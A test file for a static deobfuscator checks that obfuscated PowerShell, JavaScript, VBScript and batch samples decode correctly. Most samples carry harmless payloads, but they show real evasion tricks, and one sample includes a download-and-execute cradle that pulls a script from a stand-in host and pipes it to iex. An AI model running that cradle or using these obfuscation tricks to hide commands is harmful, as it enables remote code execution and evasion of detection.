// Static script deobfuscation (src/components/binary/lib/core.js deobfuscateLayers / analyzeScript).
// Run: node tests/deobfuscate.test.mjs
import { analyzeScript, identifyFile, deobfuscateLayers, deobfuscationNotes } from '../src/components/binary/lib/core.js';

let pass = 0, fail = 0;
const ok = (n, c, d = '') => { if (c) { pass++; console.log(`PASS  ${n}`); } else { fail++; console.log(`FAIL  ${n}${d ? `  ${d}` : ''}`); } };
const b64u16 = (s) => Buffer.from(s, 'utf16le').toString('base64');
const inner = `iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${Buffer.from('Write-Host qa-benign').toString('base64')}')))`;
const cases = [
  ['01-nested.ps1', `iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('${b64u16(inner)}')))`, 'Write-Host qa-benign'],
  ['02-mixedcase.ps1', "InVoKe-ExPrEsSiOn ('Wr'+'ITE-hO'+'st qa-benign')", 'WrITE-hOst qa-benign'],
  ['03-format.ps1', `& ("{1}{0}{2}" -f 'ite-Ho','Wr','st') qa-benign`, 'Write-Host'],
  ['04-reversed.ps1', "$r='ngineb-aq tsoH-etirW'; iex (-join ($r[-1..-($r.Length)]))", 'Write-Host qa-benign'],
  ['05-chararith.ps1', "iex ([string]::join('', ((87,114,105,116,101,45,72,111,115,116,32,113,97) | % {[char]($_)})))", 'Write-Host qa'],
  ['06-envslice.ps1', "& ($env:ComSpec[4,15,25]-join'') 'Write-Host qa-benign'", 'Write-Host qa-benign'],
  ['07-b64chunks.ps1', `$a='VwByAGkAdABl';$b='AC0ASABvAHMAdAAgAH';$c='EAYQAtAGIAZQBuAGkAZwBuAA=='; iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($a+$b+$c)))`, 'Write-Host qa-benign'],
  ['08-hexoct.js', 'var s="\\x57\\x53\\x63\\x72\\x69\\x70\\x74\\x2e\\x45\\x63\\x68\\x6f\\x28\\x22\\161\\141\\x22\\x29"; eval(s);', 'WScript.Echo("qa")'],
  ['09-unescape.js', 'eval(unescape("%57%53%63%72%69%70%74%2E%45%63%68%6F%28%22%71%61%22%29"));', 'WScript.Echo("qa")'],
  ['10-chrchain.vbs', 'Execute Chr(77) & Chr(115) & Chr(103) & Chr(66) & Chr(111) & Chr(120) & Chr(32) & Chr(34) & Chr(113) & Chr(97) & Chr(34)', 'MsgBox "qa"'],
  ['13-batvar.bat', '@echo off\r\nset a=pow&set b=ersh&set c=ell\r\n%a%%b%%c% -nop -c "Write-Host qa-benign"\r\n', 'powershell -nop -c "Write-Host qa-benign"'],
  ['14-fromcharcode.js', 'var f=String.fromCharCode(87,83,99,114,105,112,116,46,69,99,104,111,40,34,113,97,34,41);eval(f);', 'WScript.Echo("qa")'],
  ['15-replace.ps1', "iex ('Wr#ite-Ho#st qa-be#nign'.Replace('#',''))", 'Write-Host qa-benign'],
  ['16-ticks.ps1', "I`nv`oke-`Exp`ression 'W`rite-Host qa-benign'", 'Write-Host qa-benign'],
  ['vbs-quotes.vbs', 'Dim s\r\ns = "WScript.Echo" & " " & """qa"""\r\nExecute s', 'WScript.Echo "qa"'],
];
for (const [name, src, want] of cases) {
  const b = new TextEncoder().encode(src);
  const r = analyzeScript(b, identifyFile(b, name));
  const texts = (r.layers || []).map((l) => l.text);
  ok(`${name}: decoded text contains ${JSON.stringify(want)}`, texts.some((t) => t.includes(want)), JSON.stringify(texts.map((t) => t.slice(0, 120))));
}
// multi-statement scripts: substitution is statement-scoped, newlines and statements are kept
{
  const obf1 = "$a = 'Wr' + 'ite-' + 'Ho' + 'st'\n& $a \"qa\"\n$c = -join ([char[]](87,114,105,116,101,45,72,111,115,116,32,113,97))\nI`E`X $c\n$s = [System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('VwByAGkAdABlAC0ASABvAHMAdAAgAHEAYQA='))\nInvoke-Expression $s\n(New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1') | iex\n";
  const L1 = deobfuscateLayers(obf1, 'PowerShell');
  ok('obf1.ps1: layer 1 exact', L1[0] && L1[0].text === "$a = 'Write-Host'\n& $a \"qa\"\n$c = 'Write-Host qa'\nIEX $c\n$s = 'Write-Host qa'\nInvoke-Expression $s\n(New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1') | iex\n", JSON.stringify(L1[0] && L1[0].text));
  ok('obf1.ps1: layer 2 exact (no doubled value, no merged statements)', L1.length === 2 && L1[1].text === "$a = 'Write-Host'\n& 'Write-Host' \"qa\"\n$c = 'Write-Host qa'\nWrite-Host qa\n$s = 'Write-Host qa'\nWrite-Host qa\n(New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1') | iex\n", JSON.stringify(L1.map((l) => l.text)));
  const obf2 = 'Dim s\ns = Chr(87) & Chr(83) & Chr(99) & Chr(114) & Chr(105) & Chr(112) & Chr(116) & Chr(46) & Chr(69) & Chr(99) & Chr(104) & Chr(111) & " ""qa"""\nExecute s\nSet o = CreateObject("WScript.Shell")\no.Run "cmd /c echo qa", 0, False';
  const L2 = deobfuscateLayers(obf2, 'VBScript');
  ok('obf2.vbs: layer 1 exact (statements kept on their lines)', L2.length === 1 && L2[0].text === 'Dim s\ns = "WScript.Echo ""qa"""\nWScript.Echo "qa"\nSet o = CreateObject("WScript.Shell")\no.Run "cmd /c echo qa", 0, False', JSON.stringify(L2.map((l) => l.text)));
  const re = "$a = 'Write-'\n$a += 'Host'\niex $a\n";
  ok('reassigned variable is not substituted', deobfuscateLayers(re, 'PowerShell').length === 0, JSON.stringify(deobfuscateLayers(re, 'PowerShell')));
}
// constructs that need run-time data: text unchanged, a note names the construct
{
  const inert = [
    ['SecureString', 'PowerShell', '$enc = Get-Content key.txt\n$sec = $enc | ConvertTo-SecureString\n$plain = [Runtime.InteropServices.Marshal]::PtrToStringAuto([Runtime.InteropServices.Marshal]::SecureStringToBSTR($sec))\nWrite-Host "qa"\n', /SecureString/],
    ['PS XOR loop', 'PowerShell', '$k = (Get-Date).Second\n$b = [byte[]](1,2,3)\n$o = for ($i=0; $i -lt $b.Length; $i++) { $b[$i] -bxor $k }\nWrite-Host "qa"\n', /XOR/],
    ['JS XOR loop', 'JavaScript', 'var k = new Date().getSeconds();\nvar d = [1,2,3];\nvar s = "";\nfor (var i = 0; i < d.length; i++) { s += String.fromCharCode(d[i] ^ k); }\nWScript.Echo("qa");\n', /XOR/],
    ['VBS XOR loop', 'VBScript', 'Dim k, s, i\nk = Second(Now)\nFor i = 1 To 3\n  s = s & Chr(Asc(Mid("abc", i, 1)) Xor k)\nNext\nWScript.Echo "qa"\n', /XOR/],
    ['AES run-time key', 'PowerShell', '$aes = [System.Security.Cryptography.Aes]::Create()\n$aes.Key = [Text.Encoding]::UTF8.GetBytes((Get-Content key.txt))\n$dec = $aes.CreateDecryptor()\nWrite-Host "qa"\n', /decryption/],
    ['Assembly load', 'PowerShell', "$bytes = [IO.File]::ReadAllBytes('lib.dll')\n[Reflection.Assembly]::Load($bytes) | Out-Null\nWrite-Host \"qa\"\n", /loaded or compiled|read from a file/],
  ];
  for (const [name, lang, text, note] of inert) {
    const L = deobfuscateLayers(text, lang);
    const n = deobfuscationNotes(text, lang);
    ok(`${name}: no changed output, note "not statically decodable"`, L.length === 0 && n.some((x) => /^not statically decodable: /.test(x) && note.test(x)), JSON.stringify({ layers: L.map((l) => l.text), notes: n }));
  }
}
console.log(`deobfuscate.test.mjs: ${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
